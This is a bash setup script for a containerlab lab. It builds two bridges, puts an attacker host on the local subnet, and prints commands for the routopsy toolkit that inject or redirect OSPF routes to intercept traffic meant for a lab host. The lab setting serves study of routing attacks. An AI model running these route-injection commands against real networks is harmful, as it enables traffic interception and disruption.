#!/usr/bin/env bash
# Create the two host bridges, put the attacker on the local one, deploy.
set -euo pipefail
cd "$(dirname "$0")"
for b in clablocal clabremote; do
  ip link show "$b" >/dev/null 2>&1 || sudo ip link add "$b" type bridge
  sudo ip link set "$b" up
done
sudo ip addr replace 10.80.80.254/24 dev clablocal   # attacker on the local subnet
sudo containerlab deploy -t local.clab.yml
cat <<'MSG'

Lab up:  S (10.81.81.50) --[R1]-- H (10.80.80.50) ;  attacker = host on clablocal (10.80.80.254)
Intercept ingress traffic to the local host H (from routopsy-toolkit/):

  # transparent one-way intercept (H stays reachable; S->H transits the attacker)
  sudo .venv/bin/python main.py --interface clablocal --protocol ospf \
       --inject-local 10.80.80.50/32 --target 10.80.80.1 --scan-timeout 15

  # or terminate that traffic on the attacker (honeypot) instead of forwarding it
  sudo .venv/bin/python main.py --interface clablocal --protocol ospf \
       --redirect-local 10.80.80.50/32 --target 10.80.80.1 --scan-timeout 15

Give it ~1-2 min to converge (the attack builds a 2nd OSPF adjacency over docker0).
Verify on R1:   sudo docker exec clab-routopsylocal-r1 vtysh -c "show ip route 10.80.80.50"
Clean up:       sudo .venv/bin/python main.py --interface clablocal --protocol ospf --clean --target 10.80.80.1 ; ./destroy.sh
MSG
